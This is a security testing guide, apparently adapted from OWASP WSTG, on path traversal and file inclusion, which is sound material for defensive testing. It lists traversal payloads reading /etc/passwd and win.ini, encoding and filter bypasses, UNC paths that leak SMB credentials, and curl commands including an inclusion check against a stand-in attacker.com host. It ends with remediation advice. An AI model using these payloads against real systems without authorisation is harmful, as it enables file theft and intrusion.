## 🎯 What This Test Is For

Web apps often load files server-side — images, templates, static text — based on a parameter the user controls. If that input isn't validated, an attacker can manipulate the path to **escape the intended directory** and read/write files anywhere on the system (`/etc/passwd`, config files, source code) — or even pull in remote/malicious files. Also called: **dot-dot-slash attack**, directory traversal, directory climbing, backtracking.

> 🔥 A single unsanitized `file=` or `item=` parameter can turn into full filesystem read access — or in the worst case, remote code execution via file inclusion.

---

## 🧩 Two Testing Stages

```
1️⃣ Input Vectors Enumeration — find every parameter that touches files
2️⃣ Testing Techniques — try to actually break out of the intended directory
```

---

## 🕵️ Stage 1 — Enumerate Input Vectors

Look for any parameter that smells like it's referencing a file/path:

```
GET/POST params:
?item=ikki.html
?file=content
?home=index.htm

Cookies used for templating/dynamic content:
Cookie: TEMPLATE=flower
Cookie: PSTYLE=GreenDotRed
```

**Red flags to look for:**

```
- Parameter names like: file, page, template, item, doc, path, include, home
- Unusual file extensions in values (.html, .txt, .cfg)
- Any place a "which file to load" decision seems to be user-controlled
```

---

## 🕵️ Stage 2 — Testing Techniques

### Basic Path Traversal

```
http://example.com/getUserProfile.jsp?item=../../../../etc/passwd
Cookie: USER=1826cc8f:PSTYLE=../../../../etc/passwd
```

> ⚠️ You need to know the TARGET OS to pick a meaningful file — requesting `/etc/passwd` from an IIS (Windows) server is pointless.

### Remote File Inclusion (RFI)

```
http://example.com/index.php?file=http://www.owasp.org/malicioustxt
```

If external URLs are accepted as the "file" value, the app may fetch and execute/render attacker-controlled remote content.

### Protocol Wrapper Abuse

```
http://example.com/index.php?file=file:///etc/passwd
```

If protocols are accepted as-is, this can also be used to **probe internal services**:

```
http://example.com/index.php?file=http://localhost:8080
http://example.com/index.php?file=http://192.168.0.2:9080
```

> This becomes an SSRF-adjacent technique — accessing internal-only services through the vulnerable file parameter.

### Source Disclosure Without Traversal Characters

```
http://example.com/main.cgi?home=main.cgi
```

## Sometimes just referencing the SCRIPT ITSELF (no `../`) causes the raw source to be returned instead of executed — leaking source code.

## 🔐 Bypassing Filters — Encoding Tricks

When plain `../` gets filtered/blocked, try alternate encodings:

```
URL encoding / double encoding:
%2e%2e%2f       → ../
%2e%2e/          → ../
..%2f             → ../
%2e%2e%5c        → ..\
..%5c              → ..\
%252e%252e%255c → ..\  (double-encoded)

Unicode/UTF-8 overlong encoding (only works on vulnerable systems):
..%c0%af  → ../
..%c1%9c   → ..\
```

> 💡 Tip: if the first payload fails, don't give up — try a different encoding scheme. Devs often only sanitize the OBVIOUS `../` and miss encoded variants.

---

## 🖥️ OS-Specific Path Notes

```
Unix-like:  root = /        separator = /
Windows:    root = C:\      separator = \ or /
Classic Mac: root = <drive>  separator = :
```

### Windows-Specific Quirks (great for bypassing naive filters)

```
Shell parsing ignores trailing junk:
file.txt<        file.txt"""      file.txt<spaces>
./././file.txt   nonexistant/../file.txt

Windows API silently discards:
- trailing periods
- trailing spaces

UNC paths (can leak SMB credentials to attacker):
\\server_or_ip\path\to\file.abc
\\?\server_or_ip\path\to\file.abc

NT Device Namespace (alternate path to raw volumes):
\\.\GLOBALROOT\Device\HarddiskVolume1\
\\.\CdRom0\
```

---

## ⚪ Gray-Box Testing (Source Code Review)

If source is available, grep for file-inclusion functions directly:

```
PHP:        include(), include_once(), require(), require_once(), fopen(), readfile()
JSP/Servlet: java.io.File(), java.io.FileReader()
ASP:         include file, include virtual
```

**Useful regex for PHP:**

```
(include|require)(_once)?\s*['"(]?\s*\$_(GET|POST|COOKIE)
```

### Watch for "sanitization" that isn't

```php
filename = Request.QueryString("file");
Replace(filename, "/","\");
Replace(filename, "..\","");
```

This looks safe but ISN'T — a single-pass replace can be defeated by overlapping patterns:

```
file=....//....//boot.ini
file=....\\....\\boot.ini
```

After the replace runs once, the leftover characters reassemble into a valid traversal sequence.

> 🔑 Also worth checking: file paths that get INSERTED into a database first, then loaded dynamically later — traversal payloads can sit dormant in stored data and trigger on retrieval, which is easy to miss in a quick black-box test.

---

## 🛠️ Full Test Checklist

```bash
# 1. Enumerate suspicious parameters across the whole app
# → file, page, template, item, doc, path, include, home

# 2. Basic traversal attempts
curl "http://target.com/page.jsp?item=../../../../etc/passwd"
curl "http://target.com/page.jsp?item=..\\..\\..\\..\\windows\\win.ini"

# 3. Encoded traversal (if raw ../ is filtered)
curl "http://target.com/page.jsp?item=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
curl "http://target.com/page.jsp?item=..%c0%af..%c0%afetc%2fpasswd"

# 4. Remote file inclusion test
curl "http://target.com/index.php?file=http://attacker.com/test.txt"

# 5. Protocol wrapper / internal probing
curl "http://target.com/index.php?file=file:///etc/passwd"
curl "http://target.com/index.php?file=http://localhost:8080"

# 6. Self-referential source disclosure
curl "http://target.com/main.cgi?home=main.cgi"

# 7. Fuzz with automated tools
dotdotpwn -m http -h target.com -x 80

# 8. Source code grep (if available)
grep -rn "include\|require\|fopen\|readfile" ./src | grep '\$_GET\|\$_POST\|\$_COOKIE'
```

---

## 💡 Bug Bounty Relevance

|Finding|Severity|
|---|---|
|Arbitrary local file read (e.g. /etc/passwd, config files, source code)|🔴 Critical|
|Remote File Inclusion (RFI) leading to code execution|🔴 Critical|
|SSRF-style internal service probing via file:// or http:// wrapper|🟠 High|
|UNC path abuse leaking SMB credentials|🟠 High|
|Source disclosure of scripts (info leak, no direct file read)|🟡 Medium|
|Traversal blocked by proper canonicalization/allowlisting|✅ Not vulnerable|

---

## ⚡ Quick Wins — Always Try First

```
?file=../../../../etc/passwd
?file=..\..\..\..\windows\win.ini
?file=....//....//etc/passwd        (bypass naive single-pass filters)
?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd
?file=http://attacker.com/test.txt   (RFI check)
?file=file:///etc/passwd
```

---

## 🔧 Remediation

- Never build file paths directly from user input — use an **allowlist** of permitted filenames/IDs instead
- Canonicalize the path (resolve `../` etc.) and verify it still falls within the intended base directory BEFORE using it
- Disable remote file inclusion capability (e.g. `allow_url_include=Off` in PHP)
- Run the app with minimal filesystem privileges (least privilege) so even a successful traversal has limited blast radius
- Don't rely on single-pass string replacement for sanitization — validate the FINAL resolved path, not just filter patterns

---

_Source: OWASP WSTG v4.2 — WSTG-ATHZ-01_